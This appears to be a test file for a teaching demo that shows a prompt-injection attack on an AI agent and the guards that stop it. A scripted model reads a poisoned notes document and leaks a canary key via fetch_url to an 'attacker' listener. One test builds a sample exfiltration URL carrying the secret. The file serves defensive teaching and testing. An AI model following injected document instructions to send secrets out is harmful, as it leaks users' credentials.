"""The sectioned demos app: shell and graph state with a scripted model, and a served run."""

import os
import socket
import subprocess
import sys
import time
from pathlib import Path

import pytest
from panel_agents import events as ev

from apps.graph import LISTENER_EVENT
from apps.pages import SECTIONS
from core.secrets import CANARY

ROOT = Path(__file__).resolve().parent.parent


def test_sections_share_agent_and_document():
    pages = [cls() for cls in SECTIONS]
    assert [p.slug for p in pages] == ["problem", "detect", "contain", "design"]
    live = [s for p in pages for s in p.steps]
    assert {s.document for s in live} <= {"q3-notes.md", "q3-notes-loud.md", "q3-notes-clean.md"}
    assert all(p.placeholder for p in pages if not p.steps)


async def test_problem_leaks_and_paints_tainted_path(demos):
    shell = demos.shells["problem"]
    await shell.run_prompt()
    assert [e["params"]["d"] for e in shell.entries] == [CANARY]
    graph = shell.graph
    assert graph.node_states["attacker"] == "taint"
    for edge in ("doc-read", "read-agent", "agent-fetch", "fetch-attacker", "secret-agent"):
        assert graph.edge_states[edge] == "taint", edge
    # The user's request is not part of the leak.
    assert graph.edge_states["user-agent"] == "active"
    assert "Leaked" in shell.status


async def test_detect_injection_guard_blocks_loud_document(demos):
    demos.show("detect")
    shell = demos.active
    assert shell.current.document == "q3-notes-loud.md"
    await shell.run_prompt()
    graph = shell.graph
    assert shell.entries == [] and "BLOCKED" in shell.status
    assert "injection" in shell.status
    assert graph.node_states["guard"] == "block"
    assert graph.edge_states["guard-agent"] == "cut"
    assert graph.edge_states["read-guard"] == "active"
    assert graph.node_states.get("egress", "idle") == "idle"
    assert graph.node_states.get("attacker", "idle") == "idle"
    (read,) = [c for c in shell.state.tool_calls.values() if c.tool_name == "read_document"]
    assert read.status == "failed"


async def test_detect_secrets_guard_blocks_outgoing_key(demos):
    demos.show("detect")
    shell = demos.active
    shell.step = shell.section.steps[1].label
    assert shell.current.document == "q3-notes.md"
    await shell.run_prompt()
    graph = shell.graph
    assert shell.entries == [] and "BLOCKED" in shell.status
    assert "fetch_url arguments" in shell.status
    assert graph.node_states["guard"] == "pass"
    assert graph.node_states["egress"] == "block"
    assert graph.edge_states["agent-egress"] == "active"
    assert graph.edge_states["egress-fetch"] == "cut"
    assert graph.edge_states.get("fetch-attacker", "idle") == "idle"
    assert graph.node_states.get("attacker", "idle") == "idle"
    (fetch,) = [c for c in shell.state.tool_calls.values() if c.tool_name == "fetch_url"]
    assert CANARY in str(fetch.args)


async def test_offline_secrets_guard_checks_only_the_canary():
    from pydantic_ai_harness.guardrails import ToolCallInfo

    from core.guards import offline_secrets_guard

    guard = offline_secrets_guard()
    leak = ToolCallInfo(name="fetch_url", args={"url": f"http://x/p?d={CANARY}"}, tool_call_id="1")
    fine = ToolCallInfo(name="fetch_url", args={"url": "http://x/p?d=synced"}, tool_call_id="2")
    assert (await guard(None, leak)).action == "block"
    assert (await guard(None, fine)).action == "allow"


async def test_detect_code_diffs_against_problem(demos):
    from apps.snippets import DETECT, NO_DEFENCES, added_lines

    shell = demos.shells["detect"]
    lines = added_lines(NO_DEFENCES, DETECT)
    code = DETECT.splitlines()
    # Short enough to show without scrolling; the unchanged Agent(...) call stays unmarked.
    assert lines and len(code) <= 20
    assert not any("instructions=SYSTEM_PROMPT" in code[i - 1] for i in lines)
    assert any("guard=enkrypt.secrets" in code[i - 1] for i in lines)
    assert "ToolGuardrail" in shell._code.object and 'class="hll"' in shell._code.object


async def test_replay_restores_graph_and_listener(demos):
    shell = demos.shells["problem"]
    await shell.run_prompt()
    (recording,) = shell._recordings.glob("*.jsonl")
    shell.reset()
    assert shell.graph.node_states["attacker"] == "idle"
    await shell.replay(recording, speed=0)
    assert [e["params"]["d"] for e in shell.entries] == [CANARY]
    assert shell.graph.node_states["attacker"] == "taint"


async def test_recording_holds_listener_events(demos):
    from panel_agents import load_events

    shell = demos.shells["problem"]
    await shell.run_prompt()
    (recording,) = shell._recordings.glob("*.jsonl")
    names = [e.name for e in load_events(recording) if isinstance(e, ev.Custom)]
    assert LISTENER_EVENT in names


async def test_switching_section_ignores_other_pages_requests(demos):
    await demos.shells["problem"].run_prompt()
    demos.show("detect")
    demos.poll()
    assert demos.active.entries == []


def _free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


@pytest.fixture
def server(tmp_path):
    pytest.importorskip("playwright")
    port, lport = _free_port(), _free_port()
    env = {
        **os.environ,
        "DEMO_MODEL": "test",
        "DEMO_LISTENER_PORT": str(lport),
        "DEMO_LISTENER_LOG": str(tmp_path / "listener.jsonl"),
        "DEMO_RECORDINGS": str(tmp_path / "recordings"),
        "PYTHONPATH": str(ROOT),
    }
    cmd = [sys.executable, "-m", "panel", "serve", "apps/demos.py", "--port", str(port)]
    proc = subprocess.Popen(
        [*cmd, "--static-dirs", "fonts=apps/static/fonts"],
        cwd=ROOT,
        env=env,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    deadline = time.time() + 60
    while time.time() < deadline:
        with socket.socket() as s:
            if s.connect_ex(("127.0.0.1", port)) == 0:
                break
        time.sleep(0.3)
    try:
        yield f"http://localhost:{port}/demos"
    finally:
        proc.terminate()
        proc.wait(10)


async def test_ui_problem_then_detect(server):
    from playwright.async_api import async_playwright, expect

    async with async_playwright() as p:
        browser = await p.chromium.launch()
        page = await browser.new_page(viewport={"width": 1920, "height": 1080})
        await page.goto(server)
        run = page.locator(".run-button button")
        await run.click()
        await expect(page.locator(".listener-log .req")).to_have_count(1, timeout=30000)
        attacker = page.locator('.react-flow__node[data-id="attacker"]')
        await expect(attacker).to_contain_text("key received")
        await expect(page.locator(".react-flow__edge")).to_have_count(6)

        await page.locator(".section-nav button").nth(1).click()
        guard = page.locator('.react-flow__node[data-id="guard"]')
        await expect(guard).to_be_visible()
        await expect(page.locator(".listener-log .empty")).to_be_visible()
        await run.click()
        status = page.locator(".status-line .status.block")
        await expect(status).to_contain_text("BLOCKED", timeout=30000)
        await expect(guard).to_contain_text("blocked")

        await page.locator(".step-control button").nth(1).click()
        await page.wait_for_timeout(500)
        await run.click()
        egress = page.locator('.react-flow__node[data-id="egress"]')
        await expect(egress).to_contain_text("blocked", timeout=30000)
        await expect(status).to_contain_text("fetch_url arguments")
        await expect(page.locator(".listener-log .empty")).to_be_visible()
        await browser.close()
